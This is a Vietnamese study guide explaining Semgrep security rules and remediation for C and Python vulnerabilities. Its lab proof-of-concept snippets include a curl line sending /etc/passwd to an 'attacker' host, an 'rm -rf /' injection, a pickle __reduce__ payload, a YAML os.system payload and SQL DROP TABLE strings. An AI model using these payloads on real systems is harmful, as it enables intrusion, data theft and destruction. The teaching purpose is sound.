Dưới đây là một **file Markdown chi tiết** (tiếng Việt) giải thích từng rule trong thư mục `rules/`, mô tả tại sao đoạn code bị vuln, cách attacker có thể khai thác, ví dụ PoC đơn giản, và cách sửa/giảm thiểu. Bạn có thể lưu thành `semgrep_rules_explained.md`.

---

# Semgrep rules — Giải thích chi tiết & bài tập ôn tập

**Mục đích:** Tài liệu này trình bày từng rule trong thư mục `rules/` của bạn, giải thích vì sao code bị lỗ hổng, cách tấn công có thể diễn ra (mô tả exploit / PoC ở mức bài tập), cách khắc phục và các tip kiểm thử. Dùng để ôn tập và chuẩn bị cho buổi lab/test.

---

## Mục lục

1. [C: `c_bof.yml`](rules/c_bof.yml)
2. [Python: Command injection (`py_cmdinj_taint.yml`)](rules/2-python-command-injection-py_cmdinj_taintyml)
3. [Python: Path traversal (file write) (`py_path_traversal.yml`)](rules/3-python-path-traversal-file-write-py_path_traversalyml)
4. [Python: Insecure pickle (`py_pickle.yml`)](rules/4-python-insecure-pickle-py_pickleyml)
5. [Python: Hardcoded secrets (`py_secrets.yml`)](rules/5-python-hardcoded-secrets-py_secretsyml)
6. [Python: SQL injection (`py_sql_injection.yml`)](rules/6-python-sql-injection-py_sql_injectionyml)
7. [Python: Weak randomness (`py_weak_random.yml`)](rules/7-python-weak-randomness-py_weak_randomyml)
8. [Python: Unsafe YAML load (`py_yaml_unsafe.yml`)](rules/8-python-unsafe-yaml-load-py_yaml_unsafeyml)
9. [Tổng kết & kiểm thử Semgrep](rules/9-tổng-kết--kiểm-thử-semgrep)

---

## 1) C — `c_bof.yml`

### Rule: `c-unsafe-gets`, `c-unsafe-strcpy`, `c-unsafe-sprintf`

**Mục tiêu:** phát hiện hàm C dễ gây buffer overflow (gets, strcpy, sprintf).

### Vì sao đây là vuln

* `gets()` không kiểm soát chiều dài input => ghi tràn bộ đệm stack.
* `strcpy(dst, src)` sao chép toàn bộ `src` vào `dst` không kiểm tra kích thước `dst`.
* `sprintf()` tương tự `snprintf` nhưng không có giới hạn => ghi tràn.

### Kịch bản tấn công (how attacker exploits)

* Gửi chuỗi dài hơn kích thước buffer để ghi đè lên vùng nhớ kế cận (ví dụ guard variable, saved EIP/RIP) — có thể dẫn đến crash hoặc code execution (nếu có thể kiểm soát return address hoặc function pointer).
* Trong lab, có thể craft input dạng `A...A<addr bytes>` để viết vào saved RIP (mục tiêu: control flow hijack).

### Ví dụ (vulnerable)

```c
char buf[32];
gets(buf); // vuln: attacker có thể nhập >32 bytes
```

### PoC (lab)

* Chạy binary, gửi 1000 `A` qua stdin; quan sát crash hoặc leak.
* Với gdb: `run < <payload` hoặc `python -c 'print("A"*100)' | ./vulnerable`.

### Fix / Remediation

* Dùng `fgets(buf, sizeof buf, stdin)` thay `gets`.
* Dùng `strncpy`, `snprintf` (nhưng vẫn cẩn thận: `strncpy` không null-terminate khi src dài hơn).
* Sử dụng `strlcpy`/`strlcat` nếu có, hoặc kiểm tra kích thước thủ công.
* Bật mitigations: `-fstack-protector-strong`, `-D_FORTIFY_SOURCE=2`, ASLR, NX, PIE.

### Testing tip

* Dùng ASan/UBSan: `-fsanitize=address,undefined`.
* Kiểm tra với fuzzing (honggfuzz/afl) để tìm overflow.

---

## 2) Python — Command injection — `py_cmdinj_taint.yml`

### Rule id: `py-command-injection-taint`

**Mục tiêu:** phát hiện luồng dữ liệu user-controlled vào shell execution (os.system, subprocess(..., shell=True), v.v.)

### Vì sao đây là vuln

* Nếu user-controlled string được chạy trong shell (đặc biệt với `shell=True`), attacker có thể chèn lệnh (e.g., `; rm -rf /` hoặc `&& curl http://...`).
* Even `os.system(user_input)` chạy trực tiếp trong shell.

### Ví dụ vuln

```py
user_input = input("Insert a command: ")
os.system(user_input)   # nguy hiểm
```

### Kịch bản tấn công

* Nếu chương trình hỏi `Insert a command:` và user nhập: `date; curl http://attacker/p?cookie=$(cat /etc/passwd)` => lệnh thứ 2 sẽ chạy.
* Nếu ứng dụng web lấy query param và truyền trực tiếp vào lệnh, attacker có thể remote command execution.

### PoC (lab)

* Chạy script cục bộ, input: `whoami; uname -a` để chứng minh hai lệnh chạy.
* Trong web app, craft request chứa payload.

### Fix / Remediation

* Tránh dùng `shell=True` hoặc `os.system()` với nội dung không tin cậy.
* Sử dụng `subprocess.run([cmd, arg1, arg2])` với argument list (không qua shell).
* Validate / allow-list (whitelist) những lệnh được phép (ví dụ: map lần lượt `{"date": ["date"], "whoami": ["whoami"]}`).
* Nếu cần chạy lệnh dựa trên input, sanitize kỹ và chạy dưới user ít quyền.

### Ví dụ an toàn (từ repo của bạn)

```py
ALLOWED = {"date": ["date"], "whoami": ["whoami"]}
if cmd in ALLOWED:
    subprocess.run(ALLOWED[cmd], check=True)
else:
    print("Command not allowed")
```

### Testing tip

* Code review xem mọi chỗ dùng `os.system`, `subprocess` (đặc biệt `shell=True`).
* Kiểm thử bằng payloads đơn giản `;id` hoặc `&& cat /etc/passwd` để phát hiện.

---

## 3) Python — Path traversal (file write) — `py_path_traversal.yml`

### Rule id: `py-path-traversal-write`

**Mục tiêu:** phát hiện luồng user-controlled data đi tới hàm mở file để ghi (open(\$P, "w")) => path traversal.

### Vì sao đây là vuln

* Nếu user có thể cung cấp path như `../../etc/passwd` hoặc `/var/www/html/index.html`, attacker có thể ghi đè file hệ thống, webroot, config, cronjob, v.v.

### Kịch bản tấn công

* Ứng dụng web cho upload filename qua form; attacker set `filename=../../../../etc/crontab` rồi upload nội dung chứa reverse shell => tạo backdoor.

### Ví dụ vuln

```py
filename = request.args.get("file")
with open(filename, "w") as f:
    f.write(data)
```

### PoC (lab)

* Nếu chạy locally, sử dụng `filename=../../tmp/pwn` và kiểm tra file được tạo.
* Trong docker container/test env, thử ghi vào `/tmp` hoặc `/var/www/html`.

### Fix / Remediation

* Không chấp nhận raw path từ user.
* Normalize path và kiểm tra `os.path.realpath` nằm trong directory whitelist:

```py
base = "/srv/uploads"
target = os.path.realpath(os.path.join(base, filename))
if not target.startswith(os.path.realpath(base) + os.sep):
    raise ValueError("invalid path")
```

* Tạo filename server-side (UUID), không dùng tên do client gửi.
* Sử dụng thư mục upload riêng, set permission hạn chế.

### Testing tip

* Thử `../` sequences; thử absolute paths; kiểm thử filename unicode/encoding trick.

---

## 4) Python — Insecure deserialization (`py_pickle.yml`)

### Rule id: `py-insecure-pickle-loads`

**Mục tiêu:** phát hiện `pickle.loads(...)` dùng trên dữ liệu không tin cậy.

### Vì sao đây là vuln

* `pickle` có thể thực hiện code khi deserialize (pickle can call arbitrary constructors) — nếu dữ liệu bị kẻ tấn công kiểm soát, họ có thể thực thi mã trên host.

### Kịch bản tấn công

* Attacker gửi payload pickle được craft để thực thi `os.system("calc")` hoặc mã độc khác khi `pickle.loads` được gọi.

### Ví dụ vuln

```py
data = input("Enter serialized data: ")
obj = pickle.loads(data)  # insecure
```

### PoC (lab)

* Tạo payload exploit bằng `pickle` (ví dụ `subprocess` usage) — nhưng *cẩn thận*: chỉ thử trong sandbox. Ví dụ educational payload:

```py
import pickle, os
class Exploit(object):
    def __reduce__(self):
        return (os.system, ("echo pwned > /tmp/pwned",))

payload = pickle.dumps(Exploit())
```

* Sau đó `pickle.loads(payload)` sẽ chạy `echo ...`.

### Fix / Remediation

* Không dùng `pickle` cho dữ liệu từ network/untrusted source.
* Dùng JSON/`json.loads` nếu cần exchange data.
* Nếu cần deserialization of python objects from untrusted source => use safe serializers (e.g., `json`, `msgpack` with schema) hoặc implement allowlist-based deserialization.
* For RPC, use secure formats and authentication.

### Testing tip

* Audit codebase for `pickle.load`/`pickle.loads`, `yaml.load` (see below).
* Đặt các test đảm bảo input deserialization không đến từ public endpoints.

---

## 5) Python — Hardcoded secrets (`py_secrets.yml`)

### Rule id: `py-hardcoded-secret-like`

**Mục tiêu:** tìm chuỗi có tên biến dạng `password|secret|api_key|token...` được gán literal.

### Vì sao đây là vuln

* Hardcoded secrets trong repo => rò rỉ credentials if repo shared, dễ bị lộ khi pushing code.
* Secrets trong code khó rotate, khó audit.

### Ví dụ vuln

```py
DB_PASSWORD = "supersecretpassword"
```

### Kịch bản tấn công

* Nếu repo public/compromised, attacker dùng credential để truy cập DB, services.

### Fix / Remediation

* Đọc secrets từ environment variables hoặc secret manager:

```py
DB_PASSWORD = os.getenv("DB_PASSWORD")
```

* Dùng Vault/AWS Secrets Manager/GCP Secret Manager.
* Avoid committing secrets; add to `.gitignore`; scan repo history for secrets.
* Rotate leaked secrets.

### Testing tip

* Quét repo lịch sử (`git log --all -p`) với truffleHog/ghunt to find prior leaked secrets.
* Use pre-commit hooks to block commits with secrets.

---

## 6) Python — SQL injection (`py_sql_injection.yml`)

### Rule id: `py-sqli-taint`, `py-sqli-fstring-var-execute`

**Mục tiêu:** phát hiện luồng user input đi vào `execute()` khi query được xây dựng bằng f-string, format, `%` hoặc string concatenation => non-parameterized SQL.

### Vì sao đây là vuln

* Nếu query được xây dựng bằng nối chuỗi chứa user input, attacker có thể chèn SQL (e.g., `username = "' OR '1'='1"`).

### Ví dụ vuln

```py
username = input("Username: ")
query = f"SELECT * FROM users WHERE username = '{username}'"
cur.execute(query)
```

### Kịch bản tấn công

* Input: `admin' --` => truy vấn thành `SELECT * FROM users WHERE username = 'admin' --'` => comment rest => bypass auth.
* Input: `'; DROP TABLE users; --` => destructive SQL.

### PoC (lab)

* Tạo local sqlite db với `users` table; chạy script and input `username="'; DROP TABLE users; --"` và quan sát table bị drop (trên môi trường thử nghiệm an toàn).

### Fix / Remediation

* Always use parameterized queries:

```py
cur.execute("SELECT * FROM users WHERE username = ?", (username,))
```

* For other DBAPIs (psycopg2) use `%s` placeholders with param tuple and driver will escape.
* Avoid building SQL with string formatting.

### Testing tip

* Test common SQLi payloads: `' OR '1'='1`, `'; DROP TABLE users; --`, `admin' --`.
* Use dynamic taint analysis (Semgrep taint mode helps).

---

## 7) Python — Weak randomness for security (`py_weak_random.yml`)

### Rule id: `py-weak-random-for-security`

**Mục tiêu:** phát hiện dùng `random.*` cho mục đích bảo mật (token, OTP, password reset).

### Vì sao đây là vuln

* `random` module dùng PRNG không đủ an toàn cho secrets => attacker có thể dự đoán nếu biết internal state hoặc seed.

### Ví dụ vuln

```py
token = random.randint(100000, 999999)
```

### Kịch bản tấn công

* Nếu attacker đoán được RNG state (ví dụ service khởi tạo seed từ time), họ có thể dự đoán token reset.

### Fix / Remediation

* Dùng `secrets` module (Python 3.6+):

```py
import secrets
token = secrets.randbelow(10**6)  # hoặc secrets.choice on alphabet
token_url = secrets.token_urlsafe(16)
```

### Testing tip

* Replace `random` calls in code paths used for auth/tokens with `secrets`. Add unit tests asserting token length/entropy.

---

## 8) Python — Unsafe YAML load (`py_yaml_unsafe.yml`)

### Rule id: `py-yaml-unsafe-load`

**Mục tiêu:** phát hiện `yaml.load()` (không an toàn) với dữ liệu không tin cậy.

### Vì sao đây là vuln

* `yaml.load` (PyYAML) có thể deserialize arbitrary Python objects, gọi constructors => có thể dẫn tới code execution (giống `pickle`).
* `yaml.safe_load` chỉ tạo các cấu trúc cơ bản (dict/list/str/num) — an toàn hơn với data untrusted.

### Ví dụ vuln

```py
obj = yaml.load(data)  # insecure
```

### Kịch bản tấn công

* Attacker cung cấp payload YAML chứa `!!python/object/apply:os.system ["id > /tmp/pwned"]` hoặc tương tự để chạy lệnh.

### Fix / Remediation

* Dùng `yaml.safe_load` cho dữ liệu từ network:

```py
obj = yaml.safe_load(data)
```

* Nếu thực sự cần deserialize object custom, thiết kế schema rõ ràng, validate input, hoặc dùng formats khác.

### Testing tip

* Quét repo cho `yaml.load(` occurrences.
* Test bằng payloads chuyên dụng trong môi trường cách ly.

---

## 9) Tổng kết & kiểm thử Semgrep

### Cách dùng Semgrep hiệu quả cho lab/ôn tập

* Chạy `semgrep --config rules/ target_file.py` để scan file.
* Chạy `semgrep --config rules/ --json > semgrep-report.json` để lưu report. Bạn đã có `semgrep-report.json` và `.sarif`.
* Khi rule YAML bị syntax error (ví dụ `%` unescaped trong YAML), sửa bằng đưa pattern vào `pattern-regex` hoặc quote đúng (bạn đã gặp lỗi `%` trong file — sửa bằng dùng `pattern-regex`/quote).

### Kiểm thử/Proofs-of-Concept (safety)

* Luôn thực hiện PoC trong môi trường sandbox (local VM / container) — KHÔNG thử payload destructive trên máy production.
* Dùng Docker container throwaway hoặc VM snapshot để test exploitation.
* Dùng gdb / strace / ltrace để debug binaries; dùng `python -m pickletools` để inspect pickle payloads in research.

### Checklist remediation (quick)

* Command injection: avoid shell=True, use argument lists, whitelist commands.
* SQLi: parameterized queries.
* Pickle/YAML: don't deserialize untrusted data.
* Hardcoded secrets: env/secret manager, pre-commit secret scanning.
* Weak RNG: use `secrets`.
* Path traversal: normalize path, whitelist base directory.
* C buffer functions: use bounded APIs (`fgets`, `snprintf`), ASan, stack protector.

---

## Appendix — Ví dụ cụ thể (từ repository của bạn)

**Original vulnerable file `semgrep_sample.py`:**

```py
import os, random, sqlite3, pickle

DB_PASSWORD = "supersecretpassword"

user_input = input("Insert a command: ")
os.system(user_input)

token = random.randint(100000, 999999)
print(f"Token: {token}")

conn = sqlite3.connect('example.db')
cur = conn.cursor()
username = input("Username: ")
query = f"SELECT * FROM users WHERE username = '{username}'"
cur.execute(query)

unused_variable = 42

data = input("Enter serialised data: ")
pickle.loads(data)
```

**Sửa an toàn (`semgrep_sample_fixed.py`) — đã apply best practices:**

```py
import os, secrets, sqlite3, json, subprocess

DB_PASSWORD = os.getenv("DB_PASSWORD", "")

cmd = input("Insert a command [date|whoami]: ").strip()
ALLOWED = {"date": ["date"], "whoami": ["whoami"]}
if cmd in ALLOWED:
    subprocess.run(ALLOWED[cmd], check=True)
else:
    print("Command not allowed")

token = secrets.token_urlsafe(16)
print(f"Token: {token}")

conn = sqlite3.connect('example.db')
cur = conn.cursor()
username = input("Username: ")
cur.execute("SELECT * FROM users WHERE username = ?", (username,))
rows = cur.fetchall()
print(f"Fetched {len(rows)} rows")

data = input("Enter JSON: ")
obj = json.loads(data)
print("Parsed JSON keys:", list(obj) if isinstance(obj, dict) else type(obj).__name__)
```

---

## Gợi ý bài tập ôn tập (exercise)

1. Tìm mọi chỗ `os.system`, `subprocess.run` trong repo — xác định xem input từ đâu. Viết test exploit (safe sandbox) chứng minh nguy cơ.
2. Thử craft pickle exploit payload trong container an toàn để chứng minh `pickle.loads` có thể chạy mã.
3. Viết script kiểm tra path traversal: gửi `../../etc/passwd` làm filename vào endpoint thử nghiệm.
4. So sánh token predictability: tạo script dùng `random` vs `secrets`, đo khả năng dự đoán bằng brute-force nhỏ (lab).
5. Dùng Semgrep để mở rộng rules: detect `format()` in SQL, detect `eval()` use, detect `yaml.load` — sau đó chạy trên codebase.

---

## Tài liệu tham khảo (ngắn)

* OWASP: Injection, Insecure Deserialization, Sensitive Data Exposure.
* Python docs: `secrets`, `pickle`, `subprocess` (security recommendations).
* C secure coding: `gets` deprecated, use `fgets`; use `snprintf`.
  (Trong bài ôn, bạn có thể thêm links nếu cần — mình có thể bổ sung các liên kết chính thức nếu muốn.)

